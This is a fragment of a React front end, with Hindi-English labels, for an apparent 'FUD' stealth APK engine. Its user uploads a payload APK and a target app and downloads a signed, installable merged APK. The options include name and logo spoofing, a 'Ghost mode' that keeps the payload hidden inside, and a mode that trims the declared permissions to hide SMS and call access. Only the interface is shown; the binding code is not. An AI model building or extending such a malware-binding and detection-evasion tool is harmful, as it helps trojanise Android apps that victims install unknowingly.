                  <div className="text-[11px] font-bold text-zinc-400">v2 / v3 Signed • Installable</div>
                </div>
              </div>
              <div className="grid md:grid-cols-2 gap-4">
                <div onClick={()=>perfSrcRef.current?.click()} className="rounded-xl border-2 border-dashed border-zinc-700 bg-zinc-900/80 p-5 cursor-pointer hover:border-red-500 transition">
                  <div className="text-[11px] font-black tracking-wider text-red-400 mb-2">SOURCE FUD (AUTO)</div>
                  {perfSrcFile ? <div className="text-center py-3"><div className="text-[26px]">📤</div><div className="mt-1 font-black text-[13px] text-white truncate">{perfSrcFile.name}</div><div className="text-[11px] font-bold text-zinc-400">{(perfSrcFile.size/1e6).toFixed(2)} MB</div></div> : <div className="text-center py-3"><div className="text-[22px]">✅</div><div className="text-[12px] font-black text-white mt-1">AUTO: Nk.1 FUD</div><div className="text-[10px] font-bold text-zinc-400 mt-1">Tap for custom</div></div>}
                  <input ref={perfSrcRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setPerfSrcFile(f)}}/>
                </div>
                <div onClick={()=>perfTgtRef.current?.click()} className="rounded-xl border-2 border-dashed border-emerald-500/50 bg-zinc-900/80 p-5 cursor-pointer hover:border-emerald-400 transition">
                  <div className="text-[11px] font-black tracking-wider text-emerald-400 mb-2">TARGET APK</div>
                  {perfTgtFile ? <div className="text-center py-3"><div className="text-[26px]">📥</div><div className="mt-1 font-black text-[13px] text-white truncate">{perfTgtFile.name}</div><div className="text-[11px] font-bold text-emerald-400">{(perfTgtFile.size/1e6).toFixed(2)} MB</div></div> : <div className="text-center py-5"><div className="text-[24px] font-black text-emerald-400">↑</div><div className="text-[12px] font-black text-white mt-1">DROP TARGET APK</div></div>}
                  <input ref={perfTgtRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setPerfTgtFile(f)}}/>
                </div>
              </div>
              {perfTgtFile && (
              <div className="mt-4 grid md:grid-cols-2 gap-4">
                <div className="rounded-xl p-4 bg-zinc-900 border-2 border-zinc-800">
                  <div className="text-[11px] font-black tracking-wider text-zinc-300 mb-2">APP NAME</div>
                  <input value={perfAppName} onChange={e=>setPerfAppName(e.target.value)} placeholder="Optional (empty = original)" className="w-full bg-zinc-950 border-2 border-zinc-700 rounded-xl px-3 py-3 text-[13px] font-black text-white outline-none focus:border-red-500 placeholder:text-zinc-600" />
                </div>
                <div className="rounded-xl p-4 bg-zinc-900 border-2 border-zinc-800">
                  <div className="text-[11px] font-black tracking-wider text-zinc-300 mb-2">APP LOGO</div>
                  <div className="flex gap-1.5 mb-2">
                    {(["keep","custom","fud"] as const).map(l=>(
                      <button key={l} onClick={()=>setPerfLogoChoice(l)} className={`flex-1 py-2.5 rounded-xl text-[11px] font-black transition ${perfLogoChoice===l?"bg-red-600 text-white":"bg-zinc-950 text-zinc-400 border border-zinc-700"}`}>{l.toUpperCase()==="KEEP"?"ORIGINAL":l.toUpperCase()==="CUSTOM"?"CUSTOM":"FUD"}</button>
                    ))}
                  </div>
                  {perfLogoChoice==="custom" && (
                    <div onClick={()=>perfLogoRef.current?.click()} className="rounded-xl border-2 border-dashed border-red-500/50 bg-zinc-950 p-3 cursor-pointer text-center">
                      {perfLogoFile ? <div className="text-[11px] font-black text-red-400">{perfLogoFile.name}</div> : <div className="text-[11px] font-black text-zinc-300">TAP TO UPLOAD LOGO</div>}
                      <input ref={perfLogoRef} type="file" accept="image/*" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setPerfLogoFile(f)}}/>
                    </div>
                  )}
                </div>
              </div>
              )}

              <div className="mt-4 grid md:grid-cols-3 gap-4">
                <div className="rounded-xl p-4 bg-zinc-900 border-2 border-zinc-800">
                  <div className="text-[11px] font-black tracking-wider text-zinc-300 mb-2">FILLER IMAGES: {perfImages}</div>
                  <input type="range" min={5} max={50} value={perfImages} onChange={e=>setPerfImages(parseInt(e.target.value))} className="w-full accent-red-500" />
                </div>
                <div className="rounded-xl p-4 bg-zinc-900 border-2 border-zinc-800 flex items-center justify-between">
                  <span className="text-[11px] font-black text-zinc-200">KEEP STEALTH</span>
                  <input type="checkbox" checked={perfKeepLogo} onChange={e=>setPerfKeepLogo(e.target.checked)} className="h-5 w-5 accent-red-500"/>
                </div>
                <div className="rounded-xl p-4 bg-zinc-900 border-2 border-zinc-800">
                  <div className="text-[11px] font-black tracking-wider text-zinc-300 mb-2">MANIFEST</div>
                  <div className="flex gap-1">
                    {(["skip","merge","overwrite"] as const).map(m=>(
                      <button key={m} onClick={()=>setPerfManifestMode(m)} className={`flex-1 py-2 rounded-lg text-[10px] font-black ${perfManifestMode===m?"bg-red-600 text-white":"bg-zinc-950 text-zinc-400 border border-zinc-700"}`}>{m.toUpperCase()}</button>
                    ))}
                  </div>
                </div>
              </div>
              <div className="mt-4 rounded-xl p-4 bg-zinc-900 border-2 border-zinc-800">
                <div className="text-[11px] font-black tracking-wider text-zinc-200 mb-1">BUILD OPTION — EK CHUNO</div>
                <div className="text-[10px] text-zinc-500 mb-3">👻✨ Ghost = dusra wala build (highlighted). 💀 Classic = purana seedha build.</div>
                <div className="grid sm:grid-cols-2 gap-2.5">
                  <button onClick={()=>setPerfBuildOption("native")} className={`p-4 rounded-xl text-left border-2 transition ${perfBuildOption==="native"?"bg-sky-500/20 border-sky-400 shadow-[0_0_18px_rgba(56,189,248,0.35)]":"bg-zinc-950 border-zinc-700 hover:border-zinc-500"}`}>
                    <div className={`text-[13px] font-black ${perfBuildOption==="native"?"text-sky-300":"text-zinc-200"}`}>{perfBuildOption==="native"?"✅ ":""}👻✨ GHOST MODE</div>
                    <div className="text-[10px] text-zinc-500 mt-1">Dusra wala build — andar payload band rehta hai</div>
                  </button>
                  <button onClick={()=>setPerfBuildOption("old")} className={`p-3.5 rounded-xl text-left border-2 transition ${perfBuildOption==="old"?"bg-red-600/15 border-red-500":"bg-zinc-950 border-zinc-700 hover:border-zinc-500"}`}>
                    <div className={`text-[12px] font-black ${perfBuildOption==="old"?"text-red-400":"text-zinc-200"}`}>{perfBuildOption==="old"?"✅ ":""}💀 CLASSIC MODE</div>
                    <div className="text-[10px] text-zinc-500 mt-1">Purana wala seedha build — naam/logo same rehta hai</div>
                  </button>
                </div>
              </div>
              <div className="mt-4 rounded-xl p-4 bg-zinc-900 border-2 border-zinc-800">
                <div className="text-[11px] font-black tracking-wider text-zinc-200 mb-1">PERMISSION MODE — CLASSIC KE LIYE</div>
                <div className="text-[10px] text-zinc-500 mb-3">Mode 1 = original saari permissions rakho (154 wale samet). Mode 2 = pehle wala setting: sirf 5 asal permissions rakho, baaki hatao.</div>
                <div className="grid sm:grid-cols-2 gap-2.5">
                  <button onClick={()=>setPerfPermMode("full")} className={`p-3.5 rounded-xl text-left border-2 transition ${perfPermMode==="full"?"bg-red-600/15 border-red-500":"bg-zinc-950 border-zinc-700 hover:border-zinc-500"}`}>
                    <div className={`text-[12px] font-black ${perfPermMode==="full"?"text-red-400":"text-zinc-200"}`}>{perfPermMode==="full"?"✅ ":""}MODE 1: FULL PERMS (Original)</div>
                    <div className="text-[10px] text-zinc-500 mt-1">Koi permission nahi hatao — jaisi APK me hai waisi rakho, sirf bloat/junk/flag lagega</div>
                  </button>
                  <button onClick={()=>setPerfPermMode("five")} className={`p-3.5 rounded-xl text-left border-2 transition ${perfPermMode==="five"?"bg-amber-500/15 border-amber-500":"bg-zinc-950 border-zinc-700 hover:border-zinc-500"}`}>
                    <div className={`text-[12px] font-black ${perfPermMode==="five"?"text-amber-400":"text-zinc-200"}`}>{perfPermMode==="five"?"✅ ":""}MODE 2: HIDE SMS/CALL (5-Perm Style)</div>
                    <div className="text-[10px] text-zinc-500 mt-1">Sirf 5 asal permissions rakho (INTERNET, QUERY_ALL_PACKAGES, REQUEST_INSTALL_PACKAGES, RECEIVE_BOOT_COMPLETED, WRITE_EXTERNAL_STORAGE), baaki hatao — pehle wala setting</div>
                  </button>
                </div>
              </div>
            </div>
            <div className="glass rounded-2xl overflow-hidden border-2 border-zinc-800">
              <div className="flex items-center justify-between px-4 py-3 border-b border-zinc-800 bg-zinc-900">
                <div className="flex items-center gap-2"><div className="h-2.5 w-2.5 rounded-full bg-red-500 animate-pulse"/><span className="text-[11px] font-black tracking-wider text-zinc-200">BUILD LOG</span></div>
                <div className="text-[11px] font-black text-zinc-500">{perfLogs.length}</div>
              </div>
              <div ref={perfLogRef} className="h-[220px] overflow-auto bg-[#050608] p-4 font-mono text-[11px] leading-6">
                {perfLogs.map((l,i)=><div key={i} className="flex gap-3"><span className="text-zinc-600">{l.t}</span><span className={l.lvl==="ok"?"text-emerald-400":l.lvl==="err"?"text-red-400":"text-zinc-300"}>{l.msg}</span></div>)}
                {perfProcessing && <div className="mt-2 text-red-400 font-bold animate-pulse">▌ BUILDING...</div>}
              </div>
              <div className="p-3 bg-zinc-900 border-t border-zinc-800 flex flex-col sm:flex-row gap-2.5">
                <button disabled={!perfTgtFile||perfProcessing} onClick={handlePerfect} className="flex-1 min-h-[52px] px-4 rounded-xl bg-red-600 text-white font-black tracking-wider text-[13px] hover:bg-red-500 disabled:opacity-40 shadow-[0_0_20px_rgba(239,68,68,0.35)]">
                  {perfProcessing ? "BUILDING..." : "🚀 BUILD PERFECT APK"}
                </button>
                <button onClick={()=>{setPerfSrcFile(null); setPerfTgtFile(null); setPerfAppName(""); setPerfLogoFile(null); setPerfLogs([{t:new Date().toISOString().slice(11,19),msg:"Reset — awaiting APKs",lvl:"info"}])}} className="min-h-[48px] px-5 rounded-xl bg-zinc-950 border-2 border-zinc-700 text-[12px] font-black text-zinc-300 hover:text-white">RESET</button>
              </div>
            </div>
          </div>
          <div className="col-span-12 lg:col-span-4 space-y-5">
            <div className="glass rounded-2xl p-5 border-2 border-zinc-800">
              <div className="text-[11px] font-black tracking-wider text-red-400 mb-4">OUTPUT APK</div>
              {perfStats ? (
                <div className="space-y-4">
                  <div className="grid grid-cols-2 gap-3">
                    <div className="rounded-xl bg-zinc-900 border border-zinc-700 p-3"><div className="text-[10px] font-bold text-zinc-400">SIZE</div><div className="text-[16px] font-black text-white">{(perfStats.outputSize/1024/1024).toFixed(2)} MB</div></div>
                    <div className="rounded-xl bg-zinc-900 border border-zinc-700 p-3"><div className="text-[10px] font-bold text-zinc-400">SIGNED</div><div className="text-[11px] font-black text-emerald-400">v2 / v3 OK</div></div>
                  </div>
                  {perfDownloadUrl && <a href={perfDownloadUrl+"&download=1"} download={perfStats.outputName || "perfect_stealth.apk"} className="flex min-h-[52px] items-center justify-center rounded-xl bg-emerald-500 text-black font-black tracking-wide text-[13px] hover:bg-emerald-400">⬇️ DOWNLOAD APK</a>}
                </div>
              ) : (
                <div className="h-[200px] rounded-xl bg-zinc-900/70 border-2 border-dashed border-zinc-700 grid place-items-center text-center p-6"><div className="text-[12px] font-black text-zinc-500">NO BUILD YET</div></div>
              )}
            </div>
          </div>
        </div>
      )}

      <footer className="border-t border-zinc-800 mt-8 py-5 text-center text-[10px] font-black tracking-widest text-zinc-600">
        FUD KARO • STEALTH APK ENGINE • {new Date().getFullYear()}
      </footer>
    </main>
  )
}
